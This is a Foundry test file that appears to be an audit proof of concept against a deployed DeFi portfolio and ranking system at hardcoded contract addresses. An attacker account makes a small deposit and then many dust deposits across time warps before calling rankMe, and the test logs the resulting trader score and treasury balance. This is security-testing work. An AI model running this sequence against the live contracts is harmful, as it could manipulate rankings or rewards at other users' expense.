// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test} from "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns(bool); }
interface IF { function createProPortfolio() external; function getUserPortfolioAddress(address) external view returns(address); }
interface IV { function deposit(uint256,address) external returns(uint256); function rankMe() external; }
interface IM { function getNPoints() external view returns(uint256); function getTraderScore(address) external view returns(uint256); function totalRankSum() external view returns(uint256); }
contract Detail61Test is Test {
  receive() external payable {}
  address constant FACTORY=0xe68bf377f1F702c92e7104882d73Db7eA94D9b45;
  address constant MANAGER=0xd0cEFCeaa5743F8c5232A8BF03CdEfB72dA1310E;
  address constant TREASURY=0x9b2AE23A9693475f0588E09e814d6977821c1492;
  address constant USDC=0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
  function test_detail() public {
    emit log_named_uint("t0 treasury", TREASURY.balance);
    address attacker=address(0xBEEF1234);
    deal(USDC,attacker,10e6);
    vm.startPrank(attacker);
    IF(FACTORY).createProPortfolio();
    address v=IF(FACTORY).getUserPortfolioAddress(attacker);
    emit log_named_uint("after create treasury", TREASURY.balance);
    IERC20(USDC).approve(v,type(uint256).max);
    IV(v).deposit(1e6,attacker);
    emit log_named_uint("after dep1 treasury", TREASURY.balance);
    uint256 n=IM(MANAGER).getNPoints();
    for(uint i=1;i<n;i++){ vm.warp(block.timestamp+10); IV(v).deposit(100,attacker); }
    emit log_named_uint("after deps treasury", TREASURY.balance);
    IV(v).rankMe();
    vm.stopPrank();
    emit log_named_uint("score", IM(MANAGER).getTraderScore(attacker));
    emit log_named_uint("T", IM(MANAGER).totalRankSum());
    emit log_named_uint("n", n);
    emit log_named_uint("ts", block.timestamp);
  }
  function test_detail_3() public {
    address attacker=address(0xBEEF5678);
    deal(USDC,attacker,10e6);
    vm.startPrank(attacker);
    IF(FACTORY).createProPortfolio();
    address v=IF(FACTORY).getUserPortfolioAddress(attacker);
    IERC20(USDC).approve(v,type(uint256).max);
    IV(v).deposit(1e6,attacker);
    vm.warp(block.timestamp+10);
    IV(v).deposit(100,attacker);
    vm.warp(block.timestamp+10);
    IV(v).deposit(100,attacker);
    try IV(v).rankMe(){ emit log_string("rankMe3 ok"); emit log_named_uint("score3", IM(MANAGER).getTraderScore(attacker)); } catch { emit log_string("rankMe3 revert"); }
    vm.stopPrank();
  }
}
